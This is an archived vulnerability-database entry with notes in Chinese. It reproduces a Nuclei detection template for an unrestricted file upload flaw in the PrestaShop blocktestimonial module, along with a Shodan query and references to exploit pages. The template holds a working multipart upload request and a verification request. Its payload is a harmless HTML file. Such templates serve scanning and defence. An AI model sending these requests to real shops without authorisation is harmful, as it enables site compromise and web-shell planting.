---
title: 'prestashop-blocktestimonial-file-upload: Prestashop Blocktestimonial Modules - File Upload Vulnerability'
cve: ''
severity: 高危
type: ''
vendor: apollotheme
product: Prestashop Blocktestimonial Modules
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-blocktestimonial-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/1-OtCkWIM_kOzRjqUgKimVIkhgN6Mc6UxghLBvP1LJadvvf7NalmBMFwucUULcuXcBFJ4I6YvIDnXZp6yFEN8RjlvPIJGaubVOdRJ0Yx88SbzXJA_tqPWlR1JUpEbPQ0JW0SSxvvdg
references:
- https://github.com/indoxploit-coders/blocktestimonial-file-upload
- https://s4e.io/tools/prestashop-blocktestimonial-modules-unrestricted-file-upload-vulnerability-scanner
- https://exploit.linuxsec.org/prestashop-module-blocktestimonial-file-upload-auto-exploit/
- https://forum.prestashop.com/topic/1072486-prestashop-16-trojan-new-method/
- https://viz.greynoise.io/tags/prestashop-blocktestimonial-file-upload-exploit-attempt
---

# prestashop-blocktestimonial-file-upload: Prestashop Blocktestimonial Modules - File Upload Vulnerability

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1-OtCkWIM_kOzRjqUgKimVIkhgN6Mc6UxghLBvP1LJadvvf7NalmBMFwucUULcuXcBFJ4I6YvIDnXZp6yFEN8RjlvPIJGaubVOdRJ0Yx88SbzXJA_tqPWlR1JUpEbPQ0JW0SSxvvdg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Prestashop Blocktestimonial Modules
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: prestashop-blocktestimonial-file-upload

info:
  name: Prestashop Blocktestimonial Modules - File Upload Vulnerability
  author: MaStErChO
  severity: critical
  reference:
    - https://3xploit7.blogspot.com/2016/12/pretashop-blocktestimonial-upload-shell.html
    - https://github.com/indoxploit-coders/blocktestimonial-file-upload
    - https://exploit.linuxsec.org/prestashop-module-blocktestimonial-file-upload-auto-exploit
  classification:
    cwe-id: CWE-434
  metadata:
    max-request: 2
    framework: prestashop
    shodan-query: "http.component:\"prestashop\""
    product: ap_pagebuilder
    vendor: apollotheme
  tags: intrusive,file-upload,blocktestimonial,prestashop,vuln
variables:
  filename: '{{rand_base(7, "abc")}}'
  data: '{{rand_base(6, "abc")}}'

http:
  - raw:
      - |
        POST /modules/blocktestimonial/addtestimonial.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryLSo7Btb6nGcpR9Cl

        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl
        Content-Disposition: form-data; name="testimonial_submitter_name"

        {{data}}
        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl
        Content-Disposition: form-data; name="testimonial_title"

        {{data}}
        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl
        Content-Disposition: form-data; name="testimonial_main_message"

        {{data}}
        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl
        Content-Disposition: form-data; name="testimonial_img"; filename="{{filename}}.html"
        Content-Type: text/html

        <html>
        <body>
        <h1>{{data}}</h1>
        </body>
        </html>

        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl
        Content-Disposition: form-data; name="testimonial"

        Submit Testimonial
        ------WebKitFormBoundaryLSo7Btb6nGcpR9Cl--

      - |
        GET /upload/{{filename}}.html HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 3
    matchers-condition: and
    matchers:
      - type: word
        part: body_1
        words:
          - "Your testimonial was submitted successfully."

      - type: word
        part: body_2
        words:
          - "{{data}}"
# digest: 490a0046304402201723102f369056843fe0785ff7f967fdda759a217f3e8b0efac48ddd814446b702205024b865c3feaca9980b9116bc04a03175fb977f1e623599172ef07d3f64f8d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_prestashop-blocktestimonial-file-upload-prestashop-blocktestimonial-modules-file-upload-vu.yaml`](../../pocs/2025/2025_prestashop-blocktestimonial-file-upload-prestashop-blocktestimonial-modules-file-upload-vu.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/prestashop/prestashop-blocktestimonial-file-upload.yaml
- https://github.com/indoxploit-coders/blocktestimonial-file-upload
- https://s4e.io/tools/prestashop-blocktestimonial-modules-unrestricted-file-upload-vulnerability-scanner
- https://exploit.linuxsec.org/prestashop-module-blocktestimonial-file-upload-auto-exploit/
- https://forum.prestashop.com/topic/1072486-prestashop-16-trojan-new-method/
- https://viz.greynoise.io/tags/prestashop-blocktestimonial-file-upload-exploit-attempt
